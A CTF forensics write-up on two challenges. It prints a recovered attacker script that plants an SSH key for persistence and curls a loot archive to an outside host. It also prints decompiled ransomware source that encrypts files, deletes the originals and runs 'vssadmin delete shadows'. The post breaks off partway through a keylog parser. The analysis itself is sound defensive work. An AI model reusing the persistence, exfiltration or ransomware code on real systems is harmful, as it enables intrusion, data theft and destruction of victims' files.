---
title: "HackTheBox Global Cyber Skills Benchmark 2026 - Forensics Writeups"
description: "2 CyberBenchmark 2026 writeups: The Gilded Ghost, Stay Hydrated."
pubDate: 2026-05-15
lang: en
category: writeup
ctf: "HackTheBox Global Cyber Skills Benchmark 2026"
tags:
  - "Writeup"
  - "Forensics"
  - "CyberBenchmark"
cover: "/images/covers/cyberbenchmark-2026.jpg"
---

## The Gilded Ghost

### 1. Analysis
#### Task 1

```text
What filesystem is used in the USB image?
```

- We're given a file named `usb.img`. Running `file` on it shows it's a `DOS/MBR boot sector` with a partition starting at sector `2048`. So we can use `fsstat` to inspect it further:

![](/images/posts/the-gilded-ghost/2026-05-15_21-06.png)

> **DOS/MBR boot sector**: the first sector of a storage device using the MBR partitioning scheme. It contains boot code and a partition table where each entry describes the partition type, starting offset, and size.

> **FAT32**: a filesystem in Microsoft's FAT family that uses a 32-bit File Allocation Table to manage clusters and store files. It's commonly used on USB drives, SD cards, and removable media because of its broad cross-OS compatibility.

So the answer is: `FAT32`

#### Task 2
```text
What is the partition start offset (in sectors) for the filesystem?
```

- We already found this in the previous task.

So the answer is: `2048`

#### Task 3
```text
What file explains how to use the payload?
```

- Let's open the `.img` file in `FTK Imager` to check its contents:

![](/images/posts/the-gilded-ghost/2026-05-15_21-06_1.png)

- There are 5 files on the drive: `D9_manifesto.txt`, `OATH_TO_SILAS_VANE.txt`, `payload.enc`, `README.txt`, and `setup.sh`.

- As shown in the screenshot above, `README.txt` contains instructions on how to use `setup.sh` and `payload.enc`. Those two files were deleted, but FTK Imager can still read their contents, so let's analyze them right away to make the upcoming tasks easier:

```sh
#!/bin/bash
set -euo pipefail

ENC="payload.enc"
KEY="AllH4!lVANE!!!"

openssl enc -d -aes-256-cbc -pbkdf2 -iter 100000 -salt \
  -pass pass:"${KEY}" \
  -in "${ENC}" \
  -out /tmp/stage.sh

bash /tmp/stage.sh
```

![](/images/posts/the-gilded-ghost/2026-05-15_21-06_2.png)

> **openssl**: an open-source toolkit for cryptographic tasks such as encrypting/decrypting data, generating and managing certificates, keys, hashes, and digital signatures, as well as SSL/TLS protocols. In the command above, `enc` is OpenSSL's file encryption/decryption subcommand.

- From those steps, we can recover `stage.sh` by following the instructions in `README.txt`.

So the answer is: `README.txt`


#### Task 4
```text
What is the Sleuth Kit metadata address (inode number shown by fls) for the deleted setup.sh file?
```

> **Sleuth Kit**: a forensic toolkit for analyzing filesystem images. Its `fls` utility lists files along with their metadata address/inode for each entry, including deleted files.

- So we can run `fls` to check the metadata address of `setup.sh`:

```bash
fls -o 2048 -rd usb.img | grep -i "setup.sh"
```

![](/images/posts/the-gilded-ghost/2026-05-15_21-07.png)

So the answer is: `13`



#### Task 5
```text
What encryption algorithm is used to protect the payload? (format: ***-***-***)
```

- We already analyzed `setup.sh` above.

So the answer is: `aes-256-cbc`



#### Task 6
```text
What key/passphrase is used to decrypt the encrypted payload?
```

- We already analyzed `setup.sh` above.

So the answer is: `AllH4!lVANE!!!`


#### Task 7
```text
What is the attacker's SSH public key comment/identity string?
```

- Let's decrypt `payload.enc` to recover `stage.sh`:

```bash
openssl enc -d -aes-256-cbc -pbkdf2 -iter 100000 -salt \
  -pass pass:"${KEY}" \
  -in "${ENC}" \
  -out /tmp/stage.sh
```

![](/images/posts/the-gilded-ghost/2026-05-15_21-08.png)

- Contents of `stage.sh`:

```sh
#!/bin/bash
set -euo pipefail

EXFIL_URL="http://uplink.korvia.gov:8080/api/v1/ingest"

GHOST_PUB='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPnCjVpE+SqRDTKLN5IYDYULJGXmAItja5qNt34cma07 D9:GildedWeaver:Ghost'

# --- Persistence: add attacker SSH key ---
mkdir -p "${HOME}/.ssh" 2>/dev/null || true
chmod 700 "${HOME}/.ssh" 2>/dev/null || true

AUTH_KEYS="${HOME}/.ssh/authorized_keys"
touch "${AUTH_KEYS}" 2>/dev/null || true
chmod 600 "${AUTH_KEYS}" 2>/dev/null || true

# Append only if not already present
grep -qxF "${GHOST_PUB}" "${AUTH_KEYS}" 2>/dev/null || echo "${GHOST_PUB}" >> "${AUTH_KEYS}" 2>/dev/null || true

# --- Enumeration ---
OUTDIR="/tmp/gw"
mkdir -p "${OUTDIR}"

{
  echo "[D9] unit=GildedWeaver operator=Ghost"
  date 2>/dev/null || true
  echo
  echo "[whoami]"
  id 2>/dev/null || true
  echo
  echo "[hostname]"
  hostname 2>/dev/null || true
  echo
  echo "[uname]"
  uname -a 2>/dev/null || true
  echo
  echo "[ip]"
  (ip a || ifconfig) 2>/dev/null || true
  echo
  echo "[routes]"
  (ip route || route -n) 2>/dev/null || true
  echo
  echo "[processes]"
  ps aux 2>/dev/null || true
} > "${OUTDIR}/survey.txt"

# Bundle the loot
tar -czf "${OUTDIR}/loot.tar.gz" -C "${OUTDIR}" survey.txt 2>/dev/null || true

# --- Exfil ---
if command -v curl >/dev/null 2>&1; then
  curl -sS -m 3 -X POST -F "file=@${OUTDIR}/loot.tar.gz" "${EXFIL_URL}" >/dev/null 2>&1 || true
fi
```

- Here's what the script does:
  1. Adds the attacker's SSH public key to `${HOME}/.ssh/authorized_keys` for persistence.
  2. Collects system information including current user, hostname, kernel, IP addresses, routes, and running processes.
  3. Writes the output to `/tmp/gw/survey.txt` and archives it into `/tmp/gw/loot.tar.gz`.
  4. Uses `curl` to exfiltrate `/tmp/gw/loot.tar.gz` to `http://uplink.korvia.gov:8080/api/v1/ingest`.

So the answer is: `D9:GildedWeaver:Ghost`



#### Task 8
```text
What is the full path of the file that was exfiltrated?
```

- We see `OUTDIR` is set to `"/tmp/gw"`, and the collected data is archived to `"${OUTDIR}/loot.tar.gz"`.

So the answer is: `/tmp/gw/loot.tar.gz`


#### Task 9
```text
What is the exfiltration destination (full URL path)?
```

- We can find this URL right at the top of `stage.sh`.

So the answer is: `http://uplink.korvia.gov:8080/api/v1/ingest`

### 2. Questions and Answers
<table style="width: 100%; border-collapse: collapse; color: #ffffff; background-color: #1e1e1e; font-family: sans-serif;">
  <thead>
    <tr style="background-color: #333333;">
      <th style="border: 1px solid #444444; padding: 10px; text-align: center; width: 5%;">Task</th>
      <th style="border: 1px solid #444444; padding: 10px; text-align: center; width: 55%;">Question</th>
      <th style="border: 1px solid #444444; padding: 10px; text-align: center; width: 40%;">Answer</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">1</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What filesystem is used in the USB image?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">FAT32</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">2</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What is the partition start offset (in sectors) for the filesystem?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">2048</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">3</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What file explains how to use the payload?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">README.txt</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">4</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What is the Sleuth Kit metadata address (inode number shown by fls) for the deleted setup.sh file?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">13</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">5</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What encryption algorithm is used to protect the payload? (format: ***-***-***)</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">aes-256-cbc</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">6</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What key/passphrase is used to decrypt the encrypted payload?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">AllH4!lVANE!!!</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">7</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What is the attacker's SSH public key comment/identity string?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">D9:GildedWeaver:Ghost</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">8</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What is the full path of the file that was exfiltrated?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">/tmp/gw/loot.tar.gz</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">9</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What is the exfiltration destination (full URL path)?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">http://uplink.korvia.gov:8080/api/v1/ingest</td>
    </tr>
  </tbody>
</table>

---

## Stay Hydrated

### 1. Evidence Analysis
#### Initial Analysis
Unzipping the provided archive gives us a `.vhdx` virtual disk and an EWF image (`.E01`) of a data volume.

![](/images/posts/stay-hydrated/pic1.png)

I loaded both images into `FTK Imager` to inspect their contents:

![](/images/posts/stay-hydrated/pic2.png)

![](/images/posts/stay-hydrated/pic3.png)

Digging into the `D.E01` data volume, I noticed a suspicious `.exe` file right at `[root]\main.exe`:

![](/images/posts/stay-hydrated/pic4.png)

At the same time, lots of files on the drive appear in pairs:

```text
resume.pdf
resume.pdf.enc

Tax.7z
Tax.7z.enc

opensourcepos.7z
opensourcepos.7z.enc
```

A quick look shows that each `.enc` file is consistently 256 bytes larger than its original counterpart. From that, I formed a quick hypothesis:

1. The file contents are encrypted with a symmetric key.
2. That symmetric key (or related data) is wrapped with RSA-2048.
3. The 256-byte blob is appended to the end of each `.enc` file.

![](/images/posts/stay-hydrated/pic5.png)

#### Wiper's Logic
After extracting `main.exe` and checking it with [VirusTotal](www.virustotal.com) and `Detect It Easy`, it turns out this is indeed the wiper/ransomware executable mentioned in the challenge.

![](/images/posts/stay-hydrated/pic6.png)

![](/images/posts/stay-hydrated/pic7.png)

Since it's packed with PyInstaller, I used [pycdc](https://github.com/zrax/pycdc) to decompile it back to Python source:

![](/images/posts/stay-hydrated/pic8.png)


```py
# Source Generated with Decompyle++
# File: main.pyc (Python 3.11)

from Crypto.PublicKey import RSA
from Crypto.Cipher import AES, PKCS1_OAEP
from Crypto.Util import Counter
import argparse
import os
import sys
import base64
import subprocess

def discoverFiles(startpath):
Unsupported opcode: RETURN_GENERATOR (109)
    pass
# WARNING: Decompyle incomplete


def modify_file_inplace(filename, crypto, blocksize = (16,)):
Unsupported opcode: POP_JUMP_BACKWARD_IF_TRUE (235)
    f = open(filename, 'r+b')
    plaintext = f.read(blocksize)
# WARNING: Decompyle incomplete

AES_KEY = os.urandom(32)
SERVER_PUBLIC_RSA_KEY = '-----BEGIN PUBLIC KEY-----\nMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAqH8e7yL04ioy7lHiE/Jo\nVdyt2HQ6WsiRZu+WPu9h/Q4qK55T/p7X37SPhumD4uQVM8DyZstrIDr9t0qfQ3tv\nyhKupFTRkWgE8PjCj/ypQseKLmWhv75Cf7Eh6C/9UCT85blmd9yk6XrYrf6Zs42t\nBU6CTFWpnIGQqouzcDeS0hTrsfXpdTyEnoITwnCkXdHa4NjE4Eb8iiIcW7/Kj4Hv\nes7HBmifCfpKPMorVFk0NC2Q9Inm4sE16xVYBXP1BIIdZnkS7jogjJ+BU8q5TTnY\nejjEzUrpVRteXjEVXLOgHIqwkVMu94FSpvbPnn79HAnoSek9i0PvYf6e5gGB5LPr\nUQIDAQAB\n-----END PUBLIC KEY-----'
extension = '.enc'

def parse_args():
    parser = argparse.ArgumentParser(description = 'Ransomware')
    return parser.parse_args()


def main():
Warning: Stack history is not empty!
Warning: block stack is not empty!

    try:
        args = parse_args()
        startdirs = [
            os.getcwd()]
        server_key = RSA.importKey(SERVER_PUBLIC_RSA_KEY)
        encryptor = PKCS1_OAEP.new(server_key)
        encrypted_key = encryptor.encrypt(AES_KEY)
        encrypted_key_b64 = base64.b64encode(encrypted_key).decode('ascii')
        print('Encrypted key ' + encrypted_key_b64 + '\n')
        key = AES_KEY
        ctr = Counter.new(128)
        crypt = AES.new(key, AES.MODE_CTR, counter = ctr)
        original_files = []
        for currentDir in startdirs:
            for file in discoverFiles(currentDir):
                if not file.endswith(extension):
                    f = open(file, 'rb')
                    plaintext = f.read()
                    None(None, None)
                else:
                    with None:
                        if not None:
                            pass
                ciphertext = crypt.encrypt(plaintext)
                f = open(file + extension, 'wb')
                f.write(ciphertext)
                f.write(encrypted_key)
                None(None, None)
            with None:
                if not None:
                    pass
            original_files.append(file)
            print('File encrypted: ' + file + ' -> ' + file + extension)

            try:
                continue
                except Exception:
                    e = None
                    print(f'''Failed to encrypt {file}: {str(e)}''')

                    try:
                        e = None
                        del e
                        continue
                        e = None
                        del e

                        try:
                            continue
                            continue

                            try:
                                for orig_file in original_files:
                                    os.remove(orig_file)
                                    print('Original file deleted: ' + orig_file)

                                    try:
                                        continue
                                        except (OSError, PermissionError):
                                            e = None
                                            print(f'''Failed to delete {orig_file}: {str(e)} - Skipping.''')

                                            try:
                                                e = None
                                                del e
                                                continue
                                                e = None
                                                del e

                                                try:

                                                    try:
                                                        pass
                                                    except Exception:
                                                        e = None
                                                        print(f'''Unexpected error during file deletion: {str(e)}''')

                                                        try:
                                                            e = None
                                                            del e
                                                        e = None
                                                        del e
                                                        try:

                                                            try:
                                                                subprocess.run([
                                                                    'vssadmin',
                                                                    'delete',
                                                                    'shadows',
                                                                    '/all',
                                                                    '/quiet'], check = True)

                                                                try:
                                                                    pass
                                                                except subprocess.CalledProcessError:

                                                                    try:
                                                                        pass
                                                                    try:
                                                                        pass
                                                                    except Exception:
                                                                        e = None
                                                                        print(f'''Error: {str(e)}''')
                                                                        sys.exit(1)
                                                                        e = None
                                                                        del e
                                                                    except:
                                                                        e = None
                                                                        del e

                                                                    for _ in range(100):
                                                                        return None

if __name__ == '__main__':
    main()
    return None
```

Here's how the malware works:
1. Generates a single AES key for the whole run.
2. Appends the same RSA-encrypted key blob to the end of every `.enc` file.
3. Encrypts files matching a target extension list.
4. Calls `os.remove()` to delete the original files.

Since we don't have the RSA private key, decrypting the `.enc` files directly is out of the question.

#### NTFS Data Deduplication
Continuing to browse the directory tree of `D.E01`, a very interesting set of files shows up under:

```text
System Volume Information\Dedup\ChunkStore\{GUID}.ddp\
```

![](/images/posts/stay-hydrated/pic9.png)


The notable files include:

```text
Data\00000001.00000001.ccc
Data\00000002.00000001.ccc
Data\00000003.00010000.ccc
Data\00000004.00010000.ccc
Stream\00010000.00000003.ccc
Stream\00020000.00000002.ccc
```

This is a clear sign that the volume has **NTFS Data Deduplication** enabled. Before moving on, let's briefly review how **NTFS Dedup** works:

For a regular deleted file on NTFS, `os.remove()` doesn't immediately wipe the file content from disk. Windows mainly does the following:

1. Marks the file's MFT record as no longer in-use.
2. Removes the filename from its parent directory index.
3. Marks the clusters previously belonging to `$DATA` as free in the volume bitmap.
4. The actual data is only lost once those clusters get overwritten.

So for a normal file, standard recovery means finding the deleted MFT record, grabbing the `$DATA` runlist, and carving the clusters if they haven't been overwritten yet:

```mermaid
flowchart TD
    classDef active fill:#e3f2fd,stroke:#1565c0,stroke-width:2px,color:#000
    classDef process fill:#f5f5f5,stroke:#616161,stroke-width:2px,color:#000
    classDef metadata fill:#f3e5f5,stroke:#7b1fa2,stroke-width:2px,color:#000
    classDef intact fill:#e8f5e9,stroke:#2e7d32,stroke-width:2px,color:#000
    classDef dead fill:#ffebee,stroke:#c62828,stroke-width:2px,color:#000
    classDef note fill:#fffde7,stroke:#fbc02d,stroke-width:2px,stroke-dasharray:5 5,color:#000

    Start([Active File - Allocated])
    Trigger[User calls DeleteFile / os.remove]
    Start --> Trigger
    Trigger --> Check

    subgraph Phase1 [Handle Check]
        direction TB
        Check{Open handles remaining?}
        Pending[Mark DeletePending]
        Wait[Wait for last handle to close]
        Proceed[Proceed with Deletion]
        Check -->|Yes| Pending
        Pending --> Wait
        Wait --> Proceed
        Check -->|No| Proceed
    end

    Proceed --> M1

    subgraph Phase2 [Logical Deletion & Metadata Update]
        direction TB
        M1[Remove from parent folder - Update Index]:::metadata --> M2[Clear IN_USE flag in MFT]:::metadata
        M2 --> M3[Mark clusters as Free in $Bitmap]:::metadata
    end

    M3 --> P1

    subgraph Phase3 [Physical State on Disk]
        direction TB
        P1[Old data intact - Orphaned Bytes]:::intact
        P2[Data overwritten - Overwritten]:::dead
        P1 -->|Disk reallocates clusters to new file| P2
    end

    N1[["Recovery possible:
    - Tool reads Deleted MFT Record
    - Parses $DATA runlist
    - Extracts old clusters"]]:::note
    N2[["Unrecoverable:
    - Physical data lost
    - Undelete fails"]]:::note

    P1 -.-> N1
    P2 -.-> N2
```

With NTFS Dedup, however, the logical file no longer keeps its raw content in `$DATA`. Instead:

1. The file is split into chunks.
2. Each unique chunk is stored once in `Data\*.ccc`.
3. The chunk order for each file is recorded in `Stream\*.ccc`.
4. The file on NTFS is reduced to a **dedup reparse point** pointing to Data Deduplication metadata.

What this means for us:

1. When the attacker calls `os.remove()`, the logical file disappears from the namespace, but the actual chunk data can still be sitting intact inside the ChunkStore.
2. The deleted MFT record can still retain its `$REPARSE_POINT` attribute.
3. As long as the reparse metadata, stream map, and chunk containers are still there, we can reconstruct the file completely.

That's the core insight of this challenge.

![](/images/posts/stay-hydrated/pic10.jpeg)

#### Rehydration + Final Goal
So our next goal is to recover these deleted files. This reconstruction process is called `rehydration`. To be clear, I broke it down into the following steps:

**Step 1: Find which files are Dedup reparse points**

First, as noted earlier, I need to locate files with a `$REPARSE_POINT` attribute. From [this reference](https://flatcap.github.io/linux-ntfs/ntfs/attributes/), its type code is `0xC0`, and we check the first 4 bytes of the reparse payload against `IO_REPARSE_TAG_DEDUP`, which according to [Reparse Tags](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-fscc/c8e77b37-3909-4fe6-a4ea-2b9d423b1ee4) is `0x80000013`:

```py
from dissect.ntfs.mft import Mft


MFT_FILE = "$MFT"
IO_REPARSE_TAG_DEDUP = 0x80000013


def record_size(rec):
    size = getattr(rec, "size", "-")
    if callable(size):
        try:
            size = size()
        except TypeError:
            size = "-"
    return size


print(f"{'MFT':>6} {'SIZE':>10} {'TAG/TYPE':>14} FILE")
print("-" * 70)
with open(MFT_FILE, "rb") as file:
    mft = Mft(file)

    for rec in mft.segments():
        if not rec.filename:
            continue
        if 192 not in rec.attributes:
            continue

        rp = rec.attributes[192][0]
        try:
            data = rp.value
        except Exception:
            data = b""
        if data is None:
            data = b""

        if len(data) >= 4:
            tag = int.from_bytes(data[:4], "little")
            if tag != IO_REPARSE_TAG_DEDUP:
                continue
            print(f"{rec.segment:>6} {record_size(rec):>10} 0x{tag:08x} {rec.filename}")
            continue

        print(f"{rec.segment:>6} {record_size(rec):>10} {'non-resident':>14} {rec.filename}")
```

![](/images/posts/stay-hydrated/pic11.png)

This script scans the entire `$MFT` and prints every record that has a `$REPARSE_POINT`. If the payload is resident, it checks directly for `0x80000013`; if it's non-resident, I treat it as a candidate Dedup reparse point. After looking through the list of reparse point files, I spotted two `.7z` archives with the exact same name, but different sizes and MFT record numbers:

```text
161      240726   non-resident StarlineTicketing_Release_1.0.0.7z
5104     243588   non-resident StarlineTicketing_Release_1.0.0.7z
```

Cross-checking against the original disk image, both files belong to `Projects/01_Active/Starline_Concert_Ticketing_Portal`:

![](/images/posts/stay-hydrated/pic12.png)

In that same directory, I also noticed several intact `.env` files that weren't deleted, containing interesting values like `ADMIN_KEY`:

```text
04_Development/Config/.env.uat
04_Development/Config/.env.production
04_Development/Source/StarlineTicketingPortal/.env
04_Development/Source/Client_StarlineTalent_ConcertTickets/Client_StarlineTalent_ConcertTickets/.env
```

![](/images/posts/stay-hydrated/pic13.png)

At this point, I pivoted to recovering those two `.7z` archives.

**Step 2: Use logical size to locate the Stream Map**

Once I knew which records to recover, I took their logical sizes: `240726` and `243588` bytes. These sizes let us track down the matching `Stream map` inside `Stream\*.ccc`:

> **Stream map**: a metadata structure inside `Stream` that maps a logical file to its list of chunks in the ChunkStore. For a deduplicated file, Windows uses the stream map to know which chunks belong to the file, what order to assemble them in, how large each chunk is, and which hash verifies each chunk in `Data`.

Since there isn't much public documentation on this online, with a bit of help from AI I worked out the structure of a valid `Stream map` for a file:

```c
 struct StreamMap {
      struct StreamHeader header;
      struct StreamRecord records[];
  };

  struct StreamHeader {                       // 24 bytes
      char     magic[4];                      // "Smap" = 53 6d 61 70
      uint32_t metadata_0;                    // metadata
      uint32_t metadata_1;                    // metadata
      uint32_t flags;                         // flags/metadata
      uint32_t first_chunk_offset;            // byte offset of the first chunk's Ckhr in Data/*.ccc
      uint32_t first_container;               // container holding the first chunk
  };

struct StreamRecord {                         // 64 bytes per record
      uint64_t cumulative_end_offset;         // cumulative logical size of chunks after decompression up to this point
      uint8_t  chunk_sha256[32];              // SHA-256 of the decompressed chunk data
      uint64_t stored_size_in_container;      // bytes occupied by the chunk in the .ccc file
                                              // equals logical size if uncompressed,
                                              // otherwise compressed size
      uint32_t record_id;                     // incrementing ID matching Ckhr.record_id
      uint32_t next_container;                // container holding the next chunk
      uint32_t next_chunk_offset;             // byte offset of the next chunk's Ckhr in the container
      uint32_t flags;
  };
```

On top of that, a file's `StreamMap` can be identified by walking its `StreamRecord` entries sequentially until `cumulative_end_offset` hits the exact logical size of the file. That final record still holds everything needed to recover the last chunk, including `chunk_sha256` and `stored_size_in_container`.

With the `StreamMap` layout figured out, I wrote this script to locate the exact `Smap` offsets for our two target files:

```py
import os
import struct


CHUNKSTORE = "./Dedup/ChunkStore/{77F962D7-1532-4DCD-8EC9-224C8B17741F}.ddp"
STREAM_DIR = os.path.join(CHUNKSTORE, "Stream")
TARGET_SIZES = [240726, 243588]
REC_SIZE = 64


def walk_smap(data, first_rec_off, target_size):
    off = first_rec_off
    prev_cum = 0

    while off + REC_SIZE <= len(data):
        rec = data[off:off + REC_SIZE]
        cum = struct.unpack("<Q", rec[0:8])[0]
        stored_size = struct.unpack("<Q", rec[40:48])[0]

        if cum <= prev_cum or cum > target_size or stored_size == 0:
            return False

        prev_cum = cum
        if cum == target_size:
            return True
        off += REC_SIZE

    return False


for target_size in TARGET_SIZES:
    print(f"[SIZE] {target_size}")
    count = 0

    for name in os.listdir(STREAM_DIR):
        if not name.endswith(".ccc") or "delete" in name:
            continue

        path = os.path.join(STREAM_DIR, name)
        with open(path, "rb") as f:
            data = f.read()

        off = 0
        while True:
            smap_off = data.find(b"Smap", off)
            if smap_off < 0:
                break
            off = smap_off + 1
            if smap_off + 24 > len(data):
                continue

            if not walk_smap(data, smap_off + 24, target_size):
                continue

            count += 1
            print(f"[STREAM] {path}")
            print(f"[SMAP]   0x{smap_off:x}")
    print()

```

Output:

```text
[SIZE] 240726
[STREAM] ./Dedup/ChunkStore/{77F962D7-1532-4DCD-8EC9-224C8B17741F}.ddp/Stream/00020000.00000002.ccc
[SMAP]   0x3d118

[SIZE] 243588
[STREAM] ./Dedup/ChunkStore/{77F962D7-1532-4DCD-8EC9-224C8B17741F}.ddp/Stream/00020000.00000002.ccc
[SMAP]   0x3af18
```
* *Note: From here on I'll focus on the 243588-byte record since the recovery steps for both files are identical.*

I jumped to that offset in `Dedup/ChunkStore/{77F962D7-1532-4DCD-8EC9-224C8B17741F}.ddp/Stream/00020000.00000002.ccc` using `FTK Imager` and read out the metadata:

![](/images/posts/stay-hydrated/pic14.png)

Here are the key fields I extracted:

```text
rec0:
  - cumulative_end_offset = 122773
  - logical_chunk_size    = 122773
  - stored_size           = 122773
  - hash                  = 08c56329d07278ee2e8665f527f82431ef911dd8f9d2af40b1a420e25fbc6f5d
  - current chunk         = container 0x10000, offset 0x8bc468
  - next chunk            = container 0x4, offset 0x8da458

  rec1:
  - cumulative_end_offset = 243236
  - logical_chunk_size    = 120463
  - stored_size           = 120463
  - hash                  = 5ad1070f5c9018b7caf6ce6d2c398ce55924299092326660b6f1352d12d8a90c
  - current chunk         = container 0x4, offset 0x8da458
  - next chunk            = container 0x4, offset 0x8f7b40

  rec2:
  - cumulative_end_offset = 243588
  - logical_chunk_size    = 352
  - stored_size           = 352
  - hash                  = e92fb6be037b83ba8cb2706181ed8705de9f2c82e8c6962b47e2e43f66c576ab
  - current chunk         = container 0x4, offset 0x8f7b40
  - next chunk            = end / unused
```

**Step 3: Rehydrate**
With that metadata in hand, I started rehydrating the file. First, we need to locate where each chunk lives inside the Data containers.

Again with some help from AI, I mapped out the structure of a chunk inside `Data\*.ccc`:

```c
struct CkhrChunk {
    char     magic[4];         // "Ckhr" = 43 6B 68 72
    uint8_t  version[4];       // version
    uint32_t record_id;        // matches record_id in StreamRecord
    uint32_t stored_size;      // matches stored_size_in_container in Smap
    uint8_t  metadata[24];     // metadata/flags/reserved
    uint8_t  sha256[32];       // matches chunk_sha256 in Smap
    uint8_t  preamble[16];     // not part of file content
    uint8_t  data[stored_size];// chunk payload
};
```

From here, we can use `hash` and `offset` to scan the `Data` directory for the `.ccc` container holding our archive's chunks, then dump and concatenate them in order, automatically decompressing any chunk whose `stored_size` is smaller than its `logical_size`:

```py
import os

from dissect.util.compression import lzxpress, lzxpress_huffman

CHUNKSTORE = "./Dedup/ChunkStore/{77F962D7-1532-4DCD-8EC9-224C8B17741F}.ddp"
DATA_DIR = os.path.join(CHUNKSTORE, "Data")
CKHR_HEADER_SIZE = 72
CHUNK_PREAMBLE_SIZE = 16
OUT_FILE = "StarlineTicketing_Release_1.0.0.7z"

CHUNKS = [
    {
        "name": "rec0",
        "container": 0x10000,
        "offset": 0x8BC468,
        "stored_size": 122773,
        "logical_size": 122773,
        "hash": "08c56329d07278ee2e8665f527f82431ef911dd8f9d2af40b1a420e25fbc6f5d",
    },
    {
        "name": "rec1",
        "container": 0x4,
        "offset": 0x8DA458,
        "stored_size": 120463,
        "logical_size": 120463,
        "hash": "5ad1070f5c9018b7caf6ce6d2c398ce55924299092326660b6f1352d12d8a90c",
    },
    {
        "name": "rec2",
        "container": 0x4,
        "offset": 0x8F7B40,
        "stored_size": 352,
        "logical_size": 352,
        "hash": "e92fb6be037b83ba8cb2706181ed8705de9f2c82e8c6962b47e2e43f66c576ab",
    },
]


def container_paths(container):
    paths = []
    for name in os.listdir(DATA_DIR):
        if not name.endswith(".ccc") or "delete" in name:
            continue

        parts = name.split(".")
        try:
            n1, n2 = int(parts[0], 16), int(parts[1], 16)
        except ValueError:
            continue

        if container in (n1, n2):
            paths.append(os.path.join(DATA_DIR, name))
    return paths


def maybe_decompress(data, expected_size):
    if len(data) == expected_size:
        return data

    for decompress in (lzxpress.decompress, lzxpress_huffman.decompress):
        try:
            out = decompress(data)
        except Exception:
            continue
        if len(out) == expected_size:
            return out

    raise RuntimeError(f"Cannot decompress chunk: stored={len(data)} logical={expected_size}")


def read_chunk(chunk):
    expected_hash = bytes.fromhex(chunk["hash"])

    for path in container_paths(chunk["container"]):
        with open(path, "rb") as f:
            f.seek(chunk["offset"])
            hdr = f.read(CKHR_HEADER_SIZE)

        if len(hdr) < CKHR_HEADER_SIZE:
            continue

        magic = hdr[:4]
        found_hash = hdr[40:72]
        ok = magic == b"Ckhr" and found_hash == expected_hash

        if ok:
            print(f"[{chunk['name']}] {path}")
            with open(path, "rb") as f:
                f.seek(chunk["offset"] + CKHR_HEADER_SIZE + CHUNK_PREAMBLE_SIZE)
                data = f.read(chunk["stored_size"])

            return maybe_decompress(data, chunk["logical_size"])

    raise RuntimeError(f"Chunk not found: {chunk['name']}")


recovered = bytearray()

for chunk in CHUNKS:
    recovered.extend(read_chunk(chunk))

with open(OUT_FILE, "wb") as f:
    f.write(recovered)

print(f"Output saved to: {OUT_FILE}")
```

Output:

![](/images/posts/stay-hydrated/pic15.png)

```text
[rec0] ./Dedup/ChunkStore/{77F962D7-1532-4DCD-8EC9-224C8B17741F}.ddp\Data\00000004.00010000.ccc
[rec1] ./Dedup/ChunkStore/{77F962D7-1532-4DCD-8EC9-224C8B17741F}.ddp\Data\00000004.00010000.ccc
[rec2] ./Dedup/ChunkStore/{77F962D7-1532-4DCD-8EC9-224C8B17741F}.ddp\Data\00000004.00010000.ccc
Output saved to: StarlineTicketing_Release_1.0.0.7z
```

Once I had `StarlineTicketing_Release_1.0.0.7z`, I saw its contents were encrypted with `7zAES`, though we could still list its header with `7z l`, which confirmed there's an `.env` file inside:

![](/images/posts/stay-hydrated/pic16.png)

So next, I went hunting for the password to unlock this `.7z` archive.

#### Masqueraded Process Lasso
Browsing the original disk tree under:

```text
Tool/Process Lasso
```

I spotted several `.dat` files pretending to be Process Lasso logs, which turned out to be keylogs instead:

* **Process Lasso:** a Windows utility focused on automating and managing system performance (CPU/RAM). While running, it generates plenty of `.dat` log files to track system state.

* The attacker took advantage of this as a clever disguise: configuring their keylogger to dump captured keystrokes as `.dat` files straight into the Process Lasso folder.

![](/images/posts/stay-hydrated/pic17.png)

There are 5 `.dat` files in total, though two of them (`dev01.dat` and `dev02.dat`) couldn't be read directly.

First, I wrote a quick Python script to parse the captured keystrokes:

```py
import os
import glob


def parse_keylog(file_path):
    parsed_text = ""
    
    with open(file_path, "r", encoding="utf-8") as f:
        for line in f:
            if "pressed" in line:
                try:
                    # Extract the key value such as "o" or "Key.enter"
                    key_part = line.split(", ")[1].split(" pressed")[0]
                    key_part = key_part.strip("'\"")
                    
                    # Handle special keys (starting with Key.)
                    if key_part.startswith("Key."):
                        key_name = key_part.replace("Key.", "")
                        
                        if key_name == "space":
